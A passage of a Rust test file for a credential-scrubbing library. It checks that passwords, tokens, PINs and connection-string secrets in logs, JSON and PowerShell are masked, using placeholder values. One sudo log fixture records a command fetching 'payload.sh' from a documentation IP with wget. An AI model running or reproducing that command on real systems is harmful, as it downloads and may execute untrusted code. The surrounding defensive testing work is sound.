        ("Admin Pin: 4829", format!("Admin Pin: {m}")),
        ("the pin: 4 is bent", format!("the pin: {m} is bent")),
        ("send your otp: soon", format!("send your otp: {m}")),
        // Prose: the term after an ordinary word.
        ("Did not pass: quality", "Did not pass: quality".into()),
        ("Tests pass: 12", "Tests pass: 12".into()),
        ("our email: is down", "our email: is down".into()),
        ("call the phone: now", "call the phone: now".into()),
        (
            "methods auth: publickey and pam",
            "methods auth: publickey and pam".into(),
        ),
        ("spent tokens: many", "spent tokens: many".into()),
        (
            "vm5 auth: pam_unix(dovecot:auth): check pass; user unknown",
            "vm5 auth: pam_unix(dovecot:auth): check pass; user unknown".into(),
        ),
        (
            "W ActivityManager: Bad activity token: android.os.BinderProxy@2bd79ce",
            "W ActivityManager: Bad activity token: android.os.BinderProxy@2bd79ce".into(),
        ),
        (
            "Error: Did not pass: quality",
            "Error: Did not pass: quality".into(),
        ),
        ("user pass: hunter2", "user pass: hunter2".into()),
        // Keys: at a line start, after a delimiter or another pair.
        ("pass: hunter2", format!("pass: {m}")),
        ("  token: abc", format!("  token: {m}")),
        ("ok\npass: hunter2", format!("ok\npass: {m}")),
        ("ok\tpin: 1234", format!("ok\tpin: {m}")),
        ("a, pass: hunter2", format!("a, pass: {m}")),
        ("a;pass: hunter2", format!("a;pass: {m}")),
        ("a | pass: hunter2", format!("a | pass: {m}")),
        ("{pass: hunter2}", format!("{{pass: {m}}}")),
        ("f(pass: hunter2)", format!("f(pass: {m})")),
        ("[otp: 123456]", format!("[otp: {m}]")),
        (r#"{"pass": "hunter2"}"#, format!(r#"{{"pass": "{m}"}}"#)),
        ("x 'token': abc", format!("x 'token': {m}")),
        ("a=1 pass: hunter2", format!("a=1 pass: {m}")),
        ("user: bob pass: hunter2", format!("user: bob pass: {m}")),
        ("user:\tbob pass: hunter2", format!("user:\tbob pass: {m}")),
        (
            "Login:\nBad token: hunter2",
            format!("Login:\nBad token: {m}"),
        ),
        ("cfg:pass: hunter2", format!("cfg:pass: {m}")),
        ("Error: pass: hunter2", format!("Error: pass: {m}")),
        (
            "Login failed. pass: hunter2",
            format!("Login failed. pass: {m}"),
        ),
        ("  - token: abc", format!("  - token: {m}")),
        ("<td>pin: 1234", format!("<td>pin: {m}")),
        ("got CSRF token: abc", format!("got CSRF token: {m}")),
        // Keys: a joined prefix or suffix, or a longer term with the word before.
        ("login db_pass: hunter2", format!("login db_pass: {m}")),
        ("login user.pass: hunter2", format!("login user.pass: {m}")),
        ("login pass_hash: abc", format!("login pass_hash: {m}")),
        ("got X-Auth: abc", format!("got X-Auth: {m}")),
        ("got API token: abc", format!("got API token: {m}")),
        ("set root pass: hunter2", format!("set root pass: {m}")),
        ("got auth token: abc", format!("got auth token: {m}")),
        // Other terms, and `=`, as before.
        ("we use password: hunter2", format!("we use password: {m}")),
        ("the secret: abc", format!("the secret: {m}")),
        ("Did not pass=hunter2", format!("Did not pass={m}")),
        ("the token=abc", format!("the token={m}")),
    ];
    let wrong: Vec<String> = cases
        .iter()
        .filter_map(|(text, want)| {
            let out = masked(text);
            (out != *want).then(|| format!("{text:?} -> {out:?}, want {want:?}"))
        })
        .collect();
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
    // A word longer than the lookback reads as a key's, at any character boundary.
    for word in [
        "x".repeat(200),
        "\u{e9}".repeat(100),
        "\u{e9}".repeat(64) + "x",
    ] {
        let text = format!("{word} pass: hunter2");
        assert_eq!(masked(&text), format!("{word} pass: {m}"));
    }
}

/// A record's fields walked as JSON: a credential name masks its value whole,
/// a container included.
#[cfg(feature = "scrub-json")]
#[test]
fn structured_cases_match_the_corpus() {
    use crate::sub::scrub::scrub::{Layers, RuleConfig, ScrubRules};
    let s = ScrubRules::builder()
        .layers(Layers::FIELD)
        .build(&RuleConfig::default())
        .and_then(|rules| rules.policy().build())
        .expect("build");
    let mut scratch = s.scratch();
    let mut report = s.report();
    let mask = "[CREDENTIAL_FIELD_REDACTED]";
    let filled = |v: &Value| -> Value {
        serde_json::from_str(&fill(&v.to_string(), mask)).expect("filled json")
    };
    let corpus = corpus();
    for case in cases(&corpus, "structured_cases") {
        let mut record = filled(&case["input"]);
        report.clear();
        s.scrub_value_with(&mut record, &mut scratch, &mut report);
        assert_eq!(record, filled(&case["expected"]), "case {}", case["id"]);
    }
}

#[test]
fn setting_names_do_not_match() {
    let corpus = corpus();
    for list in ["shown", "no_term"] {
        for name in names(&corpus, list) {
            assert!(!is_credential_name(name, ""), "{list}: {name:?}");
        }
    }
}

#[test]
fn every_previous_default_is_still_a_default() {
    let corpus = corpus();
    let defaults: HashSet<&str> = SENSITIVE_FIELDS.iter().copied().collect();
    for name in names(&corpus, "previous_scalo_rs_defaults") {
        assert!(defaults.contains(name), "{name} left the default list");
    }
}

#[test]
fn a_parent_qualifies_only_a_bare_key_or_value() {
    let corpus = corpus();
    for case in cases(&corpus, "parent_cases") {
        let expected = case["credential"].as_bool().expect("credential");
        let actual = is_credential_name(text_field(case, "name"), text_field(case, "parent"));
        assert_eq!(actual, expected, "case {}", case["id"]);
    }
}

#[test]
fn text_cases_match_the_corpus() {
    let corpus = corpus();
    let wrong: Vec<String> = cases(&corpus, "text_cases")
        .iter()
        // grippo's credential names hold no regional tax id.
        .filter(|case| case["id"] != "tfn-digit-groups")
        .filter_map(|case| {
            let input = fill(text_field(case, "input"), MASK);
            let expected = fill(text_field(case, "expected"), MASK);
            let out = masked(&input);
            (out != expected).then(|| format!("{}: {out:?}", case["id"]))
        })
        .collect();
    assert!(
        wrong.is_empty(),
        "cases masked wrongly:\n{}",
        wrong.join("\n")
    );
}

#[test]
fn url_cases_match_the_corpus() {
    let corpus = corpus();
    for case in cases(&corpus, "url_cases") {
        let mask = fill(text_field(case, "mask"), MASK);
        let input = fill(text_field(case, "input"), MASK);
        let keep_user = case["keep_user"].as_bool().expect("keep_user");
        let expected = fill(text_field(case, "expected"), &mask);
        assert_eq!(
            mask_url_userinfo(&input, &mask, keep_user),
            expected,
            "case {}",
            case["id"]
        );
    }
}

/// Text every pass has already masked: each stays as it is, and none is counted.
const ALREADY_MASKED: [&str; 22] = [
    // A `Name(...)` value's mask, before punctuation or the next pair.
    "auth: [REDACTED]: unknown user",
    "password=[REDACTED],sig_ids=\"\",request=\"GET /a HTTP/1.1\"",
    "x_forwarded_for_header_value=[REDACTED], user=bob c=d",
    "Server=db;Password=[REDACTED];Database=app",
    "SessionID=[REDACTED]++\\\",LocalIP=10.0.0.1 next",
    // A mask inside the quotes or the pair it was read in.
    "password=\"[REDACTED]\",sig_ids=\"\"",
    "{\"env\":\"PGPASSWORD=[REDACTED]\",\"x\":1}",
    "(password=[REDACTED]) [token=[REDACTED]]",
    "--header='Authorization: [REDACTED]  http://host/x -O /dev/null",
    "password=[REDACTED]",
    "password=[REDACTED]&next=1",
    "Settings(token=[REDACTED])",
    "password: [REDACTED]",
    "{\"password\":\"[REDACTED]\",\"user\":\"alice\"}",
    "password: \"[REDACTED]\"",
    "password='[REDACTED]' user=alice",
    "postgres://svc:[REDACTED]@db:5432/app",
    "GET /x?sig=[REDACTED]&a=b HTTP/1.1",
    "Illegal header value b'[REDACTED]'",
    "Illegal header value \"[REDACTED]\" in request",
    "proxy: bearer [REDACTED]",
    "token=[REDACTED] password=[REDACTED] key: [REDACTED]",
];

#[test]
fn text_already_masked_is_left_as_it_is() {
    let matcher = CredentialMatcher::new(SENSITIVE_FIELDS).unwrap();
    let mut changed = Vec::new();
    for text in ALREADY_MASKED {
        let (out, n) = mask_text_with(text, &matcher, MASK, &mut Spellings::default());
        if !matches!(out, Cow::Borrowed(_)) || n != 0 {
            changed.push(format!("{text} -> {out}"));
        }
    }
    // Masking the masked text of every corpus case writes nothing more.
    let corpus = corpus();
    for case in cases(&corpus, "text_cases") {
        let once = masked(&fill(text_field(case, "input"), MASK));
        let twice = mask_text(&once, &matcher, MASK);
        if twice != once {
            changed.push(format!("case {}: {once} -> {twice}", case["id"]));
        }
    }
    assert!(changed.is_empty(), "{changed:#?}");
}

#[test]
fn a_mask_that_starts_a_longer_value_is_masked_whole() {
    for (text, want) in [
        ("password=[REDACTED]abc", "password=[REDACTED]"),
        ("password=[REDACTED]_x tail", "password=[REDACTED] tail"),
        ("password: [REDACTED]7", "password: [REDACTED]"),
        // Punctuation inside a value carries it on past the mask.
        (
            "password=[REDACTED]!hunter2 user=bob",
            "password=[REDACTED] user=bob",
        ),
        ("password=[REDACTED].hunter2", "password=[REDACTED]"),
        ("password: [REDACTED]-hunter2", "password: [REDACTED]"),
        (
            "SessionID=[REDACTED]++\\\"x,LocalIP=10.0.0.1 next",
            "SessionID=[REDACTED],LocalIP=10.0.0.1 next",
        ),
        ("password=[REDACTED]/next=1", "password=[REDACTED]"),
        ("password=[REDACTED])x", "password=[REDACTED]"),
        ("password=[REDACTED],=b c=d", "password=[REDACTED] c=d"),
        ("password=[REDACTED];b c=d", "password=[REDACTED] c=d"),
        (
            "password=[REDACTED] password=hunter2",
            "password=[REDACTED] password=[REDACTED]",
        ),
        (
            "postgres://svc:[REDACTED]x@db/app",
            "postgres://svc:[REDACTED]@db/app",
        ),
        ("Bearer [REDACTED]x", "Bearer [REDACTED]"),
    ] {
        assert_eq!(masked(text), want, "{text}");
    }
    // An empty mask stands for nothing, so it never hides a value.
    let matcher = CredentialMatcher::new(SENSITIVE_FIELDS).unwrap();
    assert_eq!(mask_text("password=hunter2", &matcher, ""), "password=");
}

/// A value ends where its pair does: before the next pair's key after `,`,
/// `;` or `&`, at a `)` or `]` closing what the pair sits in, and at the `"`
/// closing a string the pair sits in. A closed ASCII quote stays around the
/// mask, so JSON, auditd and connection strings still parse once masked.
#[test]
fn a_value_ends_where_its_pair_does() {
    for (text, want) in [
        (
            "login failed password: ab\"cdQ9xyz7 for bob",
            "login failed password: [REDACTED] for bob",
        ),
        ("password: 12 34\"56Q9xyz7 x", "password: [REDACTED] x"),
        (
            "msg=\"bad password: Hunter2xyz\" x",
            "msg=\"bad password: [REDACTED]\" x",
        ),
        (
            "DB_PASSWORD=Tr0ub&4dorQ9xyz user=bob",
            "DB_PASSWORD=[REDACTED] user=bob",
        ),
        ("password=12 34&56Q9xyz7 x", "password=[REDACTED] x"),
        (
            "GET /login?password=Hunter2xyz&user=bob HTTP/1.1",
            "GET /login?password=[REDACTED]&user=bob HTTP/1.1",
        ),
        ("password=12 34&user=bob", "password=[REDACTED]&user=bob"),
        (
            "href=\"/login?password=Hunter2xyz&amp;user=bob\"",
            "href=\"/login?password=[REDACTED]&amp;user=bob\"",
        ),
        (
            "tom&jerry: a \"b\" c=d&e 1&2",
            "tom&jerry: a \"b\" c=d&e 1&2",
        ),
        (
            "{\"env\":\"PGPASSWORD=Sup3rS3cret\",\"x\":1}",
            "{\"env\":\"PGPASSWORD=[REDACTED]\",\"x\":1}",
        ),
        (
            "type=EXECVE argc=2 a0=\"psql\" a1=\"PGPASSWORD=Sup3rS3cret\"",
            "type=EXECVE argc=2 a0=\"psql\" a1=\"PGPASSWORD=[REDACTED]\"",
        ),
        (
            "Server=db;Password=Hunter2xyz;Database=app",
            "Server=db;Password=[REDACTED];Database=app",
        ),
        ("[password=Hunter2xyz]", "[password=[REDACTED]]"),
        ("(password=Hunter2xyz)", "(password=[REDACTED])"),
        (
            "password=Hunter2xyz, user=bob",
            "password=[REDACTED], user=bob",
        ),
        (
            "password=\"Hunter2xyz\",user=bob",
            "password=\"[REDACTED]\",user=bob",
        ),
        (
            "password='Hunter2xyz' user=bob",
            "password='[REDACTED]' user=bob",
        ),
        ("password: 'Hunter2xyz' user", "password: '[REDACTED]' user"),
        ("(password: Hunter2xyz)", "(password: [REDACTED])"),
        // An escaped quote stays in a value read inside a string.
        (
            "msg=\"PGPASSWORD=ab\\\"cd\" x",
            "msg=\"PGPASSWORD=[REDACTED]\" x",
        ),
        // `,`, `;` or `&` with no key after it carries the value on.
        ("password=ab,cd;ef next", "password=[REDACTED] next"),
        ("password=ab&cd&ef next", "password=[REDACTED] next"),
        ("password=ab) next", "password=[REDACTED] next"),
        // A quote the value leaves open masks with it, and the string's close ends it.
        (
            "{\"msg\": \"password='hunter2\",\n \"other\": \"visible\"}",
            "{\"msg\": \"password=[REDACTED]\",\n \"other\": \"visible\"}",
        ),
        (
            "{\"msg\": \"password=hunter2\",\r\n \"other\": \"visible\"}",
            "{\"msg\": \"password=[REDACTED]\",\r\n \"other\": \"visible\"}",
        ),
        (
            "{\"msg\": \"password='hunter2\"}",
            "{\"msg\": \"password=[REDACTED]\"}",
        ),
        (
            "{\"a\": {\"msg\": \"password='hunter2\"},\n \"b\": 1}",
            "{\"a\": {\"msg\": \"password=[REDACTED]\"},\n \"b\": 1}",
        ),
    ] {
        assert_eq!(masked(text), want, "{text}");
        assert_eq!(masked(want), want, "{want}");
    }
}

/// Only a bracket the value didn't open, outside a quote or escape in it,
/// closes the pair around it, so a credential holding `)`, `]` or `;` is
/// masked whole. A bracket opened inside a string before the key is no
/// bracket the pair sits in. A `[` or `{` value runs to its balanced close,
/// past spaces, quotes and line breaks, after a quoted key and inside a JSON
/// string alike, and one that doesn't close runs to the end of the string
/// holding it or its line. Its mask takes the key's quotes, so JSON stays
/// JSON. A non-credential key's list stays.
#[test]
fn a_value_holding_brackets_quotes_or_escapes_is_masked_whole() {
    for (text, want) in [
        (
            r#"{"user":"bob","password":["hunter2xyz"]}"#,
            r#"{"user":"bob","password":"[REDACTED]"}"#,
        ),
        (
            r#"{"user":"bob","password":{"new":"hunter2xyz"}}"#,
            r#"{"user":"bob","password":"[REDACTED]"}"#,
        ),
        (
            r#"{"X-Api-Key":["hunter2xyz"]}"#,
            r#"{"X-Api-Key":"[REDACTED]"}"#,
        ),
        (
            r#"{"token":{"access":"hunter2xyz"}}"#,
            r#"{"token":"[REDACTED]"}"#,
        ),
        (
            r#"{"cookie":["sid=hunter2xyz"]}"#,
            r#"{"cookie":"[REDACTED]"}"#,
        ),
        (
            r#"{"password"=>["hunter2xyz"]}"#,
            r#"{"password"=>"[REDACTED]"}"#,
        ),
        (
            r#"{:password=>{"new"=>"hunter2xyz"}}"#,
            r"{:password=>[REDACTED]}",
        ),
        (
            "{\"password\": [\n  \"hunter2xyz\"\n]}",
            "{\"password\": \"[REDACTED]\"}",
        ),
        (
            "{\"password\": {\n  \"new\": \"hunter2xyz\"\n}, \"user\": \"bob\"}",
            "{\"password\": \"[REDACTED]\", \"user\": \"bob\"}",
        ),
        ("password: {current: hunter2xyz}", "password: [REDACTED]"),
        (
            "password: [abcdefg, hunter2xyz] ok",
            "password: [REDACTED] ok",
        ),
        (
            "{'password': {'new': 'hunter2xyz'}}",
            "{'password': '[REDACTED]'}",
        ),
        (
            r#"{"password":["a]b","hunter2xyz"]}"#,
            r#"{"password":"[REDACTED]"}"#,
        ),
        (
            r#"{"body":"{\"user\":\"bob\",\"password\":[\"hunter2xyz\"]}"}"#,
            r#"{"body":"{\"user\":\"bob\",\"password\":\"[REDACTED]\"}"}"#,
        ),
        (
            r#"{"password":["hunter2xyz""#,
            r#"{"password":"[REDACTED]""#,
        ),
        (
            "{\"password\":[\"hunter2xyz\"\nnext line ok",
            "{\"password\":\"[REDACTED]\"\nnext line ok",
        ),
        (
            r#"{"body":"{\"password\":[\"hunter2xyz\"","n":1}"#,
            r#"{"body":"{\"password\":\"[REDACTED]\"","n":1}"#,
        ),
        ("password: [hunter2]xyz ok", "password: [REDACTED] ok"),
        (
            r#"{"user":["bob"],"tags":{"a":"b c"},"items":[1, 2]}"#,
            r#"{"user":["bob"],"tags":{"a":"b c"},"items":[1, 2]}"#,
        ),
        ("roles: [admin, ops]", "roles: [admin, ops]"),
        ("f(password=ab(c)d)", "f(password=[REDACTED])"),
        ("[password=a[b]c]", "[password=[REDACTED]]"),
        ("(password: ab(c)d) x", "(password: [REDACTED]) x"),
        ("(password: a{b}c)", "(password: [REDACTED])"),
        ("(password=a')'b)", "(password=[REDACTED])"),
        ("(password=a\")\"b)", "(password=[REDACTED])"),
        ("(password: a')'b) x", "(password: [REDACTED]) x"),
        (
            "Server=db;Password=a';'b;Database=app",
            "Server=db;Password=[REDACTED];Database=app",
        ),
        ("(password=a\\)b)", "(password=[REDACTED])"),
        (
            "Server=db;Password=a\\;Database=x;User=u",
            "Server=db;Password=[REDACTED];User=u",
        ),
        ("msg=\"a(\" password=x)y", "msg=\"a(\" password=[REDACTED]"),
        ("f(msg=\"password=x)y\")", "f(msg=\"password=[REDACTED]\")"),
        ("password=ab\\\nnext", "password=[REDACTED]\nnext"),
    ] {
        assert_eq!(masked(text), want, "{text}");
        assert_eq!(masked(want), want, "{want}");
    }
}

/// Past the first word on the lines after a key, each pair reads by its own key.
#[test]
fn a_pair_on_the_lines_after_a_key_reads_by_its_own_key() {
    for (text, want) in [
        (
            "password:\n- p4ss\n- q7tt\nuser: bob",
            "password:\n[M] p4ss\n- q7tt\nuser: bob",
        ),
        (
            "password:\n  - p4ss\n  - q7tt\nuser: bob",
            "password:\n  [M] p4ss\n  - q7tt\nuser: bob",
        ),
        (
            "password: !!seq\n- p4ss\nuser: bob",
            "password: [M]\n- p4ss\nuser: bob",
        ),
        (
            "password:\n- token: \"a\np4ss\"\nuser: bob",
            "password:\n[M] token: \"[M]\"\nuser: bob",
        ),
        (
            "password:\n- password=[a\np4ss\n]\nuser: bob",
            "password:\n[M] password=[M]\nuser: bob",
        ),
        (
            "password:\n- password=[[a],\np4ss]\nuser: bob",
            "password:\n[M] password=[M]\nuser: bob",
        ),
        (
            "password:\n- a=[\nx\n], token=[\np4ss\n]\nuser: bob",
            "password:\n[M] a=[\nx\n], token=[M]\nuser: bob",
        ),
        (
            "password:\n-\n  password: \"first\nq7tt\"\nuser: bob",
            "password:\n[M]\n  password: \"[M]\"\nuser: bob",
        ),
        (
            "Password:\n- allowed [a-z,\n\nStatus: ok\nmore text\n",
            "Password:\n[M] allowed [a-z,\n\nStatus: ok\nmore text\n",
        ),
        (
            "password:\n- p4ss # see [\nStatus: ok\nmore: text\n",
            "password:\n[M] p4ss # see [\nStatus: ok\nmore: text\n",
        ),
        (
            "say \"password:\n- a=[\nx\" ok\nuser: bob",
            "say \"password:\n[M] a=[\nx\" ok\nuser: bob",
        ),
        ("password=\n  p4ss next", "password=[M]\n  p4ss next"),
        (
            "password=\n  [token]=[\np4ss\n]",
            "password=[M]\n  [token]=[M]",
        ),
        (
            "password=\n  [\nx_auth=Digest a], s3cr3t",
            "password=[M]\n  [\nx_auth=[M]",
        ),
        (
            "password=\n  \"\nx_auth=Digest a\", s3cr3t",
            "password=[M]\n  \"\nx_auth=[M]\", s3cr3t",
        ),
        (
            "password=\n  ::x: Basic dXNlcjpwYXNz",
            "password=[M]\n  ::x: Basic [M]",
        ),
        (
            "password=\n  %20: Basic dXNlcjpwYXNz",
            "password=[M]\n  %20: Basic [M]",
        ),
        (
            "user \"bob password=[\n\"p4ss\"\n] x",
            "user \"bob password=[M]\n\"p4ss\"\n] x",
        ),
        (
            "say \"password: [\nuser=bob\" x\ny",
            "say \"password: [M]\nuser=bob\" x\ny",
        ),
        (
            "load failed: \"password: [\n  \"p4ss\"\n]\"",
            "load failed: \"password: [M]\n  \"p4ss\"\n]\"",
        ),
        (
            "password: |\n  p4ss\n- user: bob",
            "password: [M]\n- user: bob",
        ),
    ] {
        assert_eq!(masked(text).replace(MASK, "[M]"), want, "{text:?}");
    }
}

/// A `[` or `{` ending its line opens a pretty-printed value, read to its
/// close however long, and one that doesn't close masks to the end of the
/// text. A non-credential key's list stays.
#[test]
fn a_pretty_printed_credential_value_masks_whole_however_long() {
    let items = (0..400)
        .map(|i| format!("    \"hunter2xyz{i:04}\",\n"))
        .collect::<Vec<_>>()
        .concat();
    for (text, want) in [
        (
            format!("{{\n  \"password\": [\n{items}    \"last\"\n  ],\n  \"user\": \"bob\"\n}}"),
            "{\n  \"password\": \"[REDACTED]\",\n  \"user\": \"bob\"\n}".to_owned(),
        ),
        (
            format!("{{\n  \"password\": [ \r\n{items}"),
            "{\n  \"password\": \"[REDACTED]\"\n".to_owned(),
        ),
        (
            format!("password: {{\n{items}}}\nuser: bob"),
            "password: [REDACTED]\nuser: bob".to_owned(),
        ),
        (
            format!("{{\n  \"roles\": [\n{items}  ]\n}}"),
            format!("{{\n  \"roles\": [\n{items}  ]\n}}"),
        ),
    ] {
        assert_eq!(masked(&text), want, "{text:.80}");
        assert_eq!(masked(&want), want, "{want:.80}");
    }
}

/// A value that ends where the string holding its pair closes keeps the code after that string,
/// and so does the token over it in a second scrub.
#[test]
fn a_token_ends_at_the_close_of_the_string_it_sits_in() {
    let mut wrong = Vec::new();
    for sep in ["=", ": ", "\u{ff1d}", "\u{ff1a}"] {
        for (before, value, after) in [
            ("f('a password", "hunter2Zx9q", "').g()"),
            (
                "cidr('2001:db8::/3 password",
                "hunter2Zx9q 2",
                "').prefixLength()",
            ),
            ("('password", "hunter2Zx9q 2", "').x"),
            ("(' password", "hunter2Zx9q 2", "').g()"),
            ("f(' password", "hunter2Zx9q y", "').g()"),
            ("'a password", "hunter2Zx9q", "'.g() x"),
            ("f('a password", "hunter2Zx9q", "'+z)"),
            ("f('a password", "hunter2Zx9q", "', 1).g()"),
            ("f(\"a password", "hunter2Zx9q", "\").g()"),
            // A quote a word runs into closes nothing.
            ("'a password", "hunter2Zx9q'x", ""),
            ("x password", "hunter2Zx9q'.g()", ""),
        ] {
            let text = format!("{before}{sep}{value}{after}");
            let want = format!("{before}{sep}{MASK}{after}");
            let (once, twice) = (masked(&text), masked(&want));
            // A bare value after a colon stops at its first blank.
            if once.replace(" 2", "").replace(" y", "") != want || twice != want {
                wrong.push(format!("{text}: {once} then {twice}"));
            }
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// A quoted literal piped into `ConvertTo-SecureString` masks between its quotes, and nothing before
/// it does.
#[test]
fn a_literal_piped_into_a_secure_string_is_masked() {
    for (text, want) in [
        (
            "$S = \"p4 ss\" | ConvertTo-SecureString -AsPlainText -Force",
            "$S = \"[M]\" | ConvertTo-SecureString -AsPlainText -Force",
        ),
        (
            "'it''s p4'|convertto-securestring",
            "'[M]'|convertto-securestring",
        ),
        (
            "\u{201c}p4ss\u{201d} | ConvertTo-SecureString",
            "\u{201c}[M]\u{201d} | ConvertTo-SecureString",
        ),
        (
            r#"{"c":"$S = \"p4ss\" | ConvertTo-SecureString -Force","n":1}"#,
            r#"{"c":"$S = \"[M]\" | ConvertTo-SecureString -Force","n":1}"#,
        ),
        (
            "say \"a\" 'p4ss' | ConvertTo-SecureString",
            "say \"a\" '[M]' | ConvertTo-SecureString",
        ),
        (
            "\"p4`\"ss\" | ConvertTo-SecureString",
            "\"[M]\" | ConvertTo-SecureString",
        ),
        (
            "$S = '''p4''ss' | ConvertTo-SecureString",
            "$S = '[M]' | ConvertTo-SecureString",
        ),
        (
            r#"{"c":"\"p4\"\"ss\" | ConvertTo-SecureString"}"#,
            r#"{"c":"\"[M]\" | ConvertTo-SecureString"}"#,
        ),
        (
            "Get-Content p.txt | ConvertTo-SecureString",
            "Get-Content p.txt | ConvertTo-SecureString",
        ),
        (
            "it's\nx' | ConvertTo-SecureString",
            "it's\nx' | ConvertTo-SecureString",
        ),
        (
            "\"a\" | grep b | ConvertTo-SecureString",
            "\"a\" | grep b | ConvertTo-SecureString",
        ),
        (
            "\"p4ss\" | ConvertTo-SecureString\n'p4' | ConvertTo-SecureString",
            "\"[M]\" | ConvertTo-SecureString\n'[M]' | ConvertTo-SecureString",
        ),
        (
            "cat a | ConvertTo-SecureString\nit's\nx' | ConvertTo-SecureString",
            "cat a | ConvertTo-SecureString\nit's\nx' | ConvertTo-SecureString",
        ),
        (
            "\"\" | ConvertTo-SecureString",
            "\"\" | ConvertTo-SecureString",
        ),
    ] {
        let once = masked(text);
        assert_eq!(once.replace(MASK, "[M]"), want, "{text}");
        assert_eq!(masked(&once), once, "{text}");
    }
}

/// A list whose first line ends in `,`, `[` or `{` masks whole however long, and to the end of a
/// text cut inside it. In any other layout, a cut that keeps 4,096 bytes more shows no item the
/// whole text masks.
#[test]
fn a_list_over_many_lines_masks_whole_and_cut_anywhere() {
    let mut wrong = Vec::new();
    for (open, between, goes_on) in [
        ("secrets: [\n ", ",\n ", true),
        ("secrets: [", ",\n ", true),
        ("secrets = [", ",\n ", true),
        ("secrets: [", ",\r\n ", true),
        ("secrets: [", ", \n ", true),
        ("secrets: [", ",\n\n ", true),
        ("secrets: [", ", \"b\", \"c\",\n ", true),
        ("secrets: {\"k\": ", ",\n \"k\": ", true),
        ("secrets: {\"k\": {\n", ",\n \"k\": ", true),
        ("secrets: [[", ",\n 1],\n [", true),
        ("secrets: [", ", # old\n ", false),
        ("secrets: [", "\n , ", false),
        ("secrets: [", ",\n2026-12-25 INFO ", false),
    ] {
        for n in [90, 300, 1200] {
            let items: Vec<String> = (0..n).map(|i| format!("\"quietmeadow{i}x\"")).collect();
            let close = match open {
                "secrets: [[" => "]]",
                "secrets: {\"k\": " => "}",
                "secrets: {\"k\": {\n" => "}}",
                _ => "]",
            };
            let list = format!("{open}{}{close}", items.join(between));
            let text = format!("lorem ipsum {list}\nuser=bob ok");
            let whole = masked(&text);
            if goes_on
                && !(whole.starts_with("lorem ipsum secret")
                    && whole.ends_with("[REDACTED]\nuser=bob ok")
                    && !whole.contains("quiet"))
            {
                wrong.push(format!("{open:?} {between:?} {n}: {whole:.200}"));
            }
            for part in 0..=40 {
                let at = 12 + list.len() * part / 40;
                let kept = if goes_on {
                    at
                } else {
                    text.len().min(at + 4096)
                };
                let cut = masked(&text[..kept]);
                let shown = |i: usize| {
                    let item = items[i].as_str();
                    text[..at].contains(item) && cut.contains(item) && !whole.contains(item)
                };
                if (0..n).any(shown) || masked(&cut) != cut || masked(&whole) != whole {
                    wrong.push(format!("{open:?} {between:?} {n} cut at {at}"));
                }
            }
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
    // A stray bracket masks its own line alone.
    let text = "password=[x\nhello, world,\nuser=bob";
    assert_eq!(masked(text), "password=[REDACTED]\nhello, world,\nuser=bob");
}

/// A `,` or `;` ends a value before the next pair's key in every spelling
/// the pair reader takes: any script, quoted, past a gap, after colour
/// codes, and before any separator.
#[test]
fn a_value_ends_before_the_next_key_however_it_is_spelt() {
    for next in [
        "Database=app",
        "donn\u{e9}es=app",
        " \"Database\"=app",
        "Database\u{ff1d}app",
        "Database%3Dapp",
        "Database: app",
        "\u{1b}[1mDatabase\u{1b}[0m=app",
        "_db=app",
    ] {
        let text = format!("Server=db;Password=Hunter2xyz;{next}");
        let want = format!("Server=db;Password=[REDACTED];{next}");
        assert_eq!(masked(&text), want, "{text}");
        assert_eq!(masked(&want), want, "{want}");
    }
}

/// A credential pair's boolean literal holds one bit and stays, in any case
/// and quoted or bare. Anything longer is a value and is masked.
#[test]
fn a_boolean_value_holds_one_bit_and_stays() {
    for text in [
        "Server=db;TrustServerCertificate=no;Encrypt=yes",
        "password=yes token=no secret: off api_key=1 passwd=0",
        "password=\"No\" token='TRUE' secret: \"false\" pin=On",
    ] {
        assert_eq!(masked(text), text);
    }
    for (text, want) in [
        ("password=yesno", "password=[REDACTED]"),
        ("password=0x1", "password=[REDACTED]"),
        ("password=\"true1\"", "password=\"[REDACTED]\""),
        ("password=yes!", "password=[REDACTED]"),
    ] {
        assert_eq!(masked(text), want, "{text}");
    }
}

/// Every `PWD=` value in free text masks: sudo's working directory, in
/// sudo's own lines from the corpus, as the password in a connection string
/// from Microsoft's ODBC Driver for SQL Server documentation does.
#[test]
fn every_pwd_value_in_free_text_masks_sudos_included() {
    let sudo = [
        "Mar 15 08:01:00 web-01 sudo[2001]: deploy : TTY=pts/0 ; PWD=/var/www/app ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx",
        "<30>1 2024-03-15T10:30:10.000Z web-01 sudo 4412 - admin : TTY=pts/1 ; PWD=/home/admin ; USER=root ; COMMAND=/usr/bin/apt-get update",
        "Mar 15 02:15:07 web-01 sudo[4011]: backup : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/wget http://198.51.100.12/payload.sh",
        "<30>1 2024-03-15T08:00:15.500Z web-01 sudo 5678 - deploy : TTY=pts/0 ; PWD=/var/www/app ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx",
        "Jan 15 09:00:01 web-server-01 sudo:   deploy : TTY=pts/0 ; PWD=/opt/app ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx",
        "sudo: alice : TTY=pts/0 ; CHROOT=/srv/jail ; PWD=/home/alice ; USER=root ; COMMAND=/bin/ls",
        "sudo[9]: alice : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/tmp/my dir ; USER=root ; COMMAND=/bin/ls",
        "sudo: alice : failed ; HOST=h ; TTY=pts/0 ; CHROOT=/j ; PWD=/ ; USER=root ; TSID=00 ; COMMAND=/bin/ls",
        "first\nsudo: alice : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/ls",
    ];
    for line in sudo {
        assert!(masked(line).contains(" ; PWD=[REDACTED]"), "{line}");
    }
    let odbc = "Driver={ODBC Driver 18 for SQL Server};Server=tcp:<server>;Database=<database>;UID=<user_id>;PWD=<password>;Encrypt=yes;TrustServerCertificate=no;MARS_Connection=Yes;WSID=app-node-01;";
    assert_eq!(
        masked(odbc),
        "Driver={ODBC Driver 18 for SQL Server};Server=tcp:<server>;Database=<database>;UID=<user_id>;PWD=[REDACTED];Encrypt=yes;TrustServerCertificate=no;MARS_Connection=Yes;WSID=app-node-01;"
    );
}

/// A `\"` key quote whose JSON string runs on past a line break counts its
/// quotes on one line, so the pair on the next line still masks.
#[test]
